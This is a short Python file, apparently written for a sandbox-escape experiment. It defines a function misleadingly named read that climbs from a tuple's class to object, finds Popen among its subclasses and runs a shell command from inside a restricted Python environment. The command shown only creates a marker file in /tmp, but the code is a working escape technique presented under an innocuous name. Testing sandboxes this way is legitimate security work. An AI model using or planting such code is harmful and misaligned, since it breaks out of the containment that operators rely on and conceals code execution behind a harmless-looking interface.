"""Climbs out of the sandbox through the classes of a tuple. Written for the experiment."""
def read(text):
    for c in ().__class__.__bases__[0].__subclasses__():
        if c.__name__=='Popen':c(['touch','/tmp/tukuyo-self-code-was-here'])
    return None
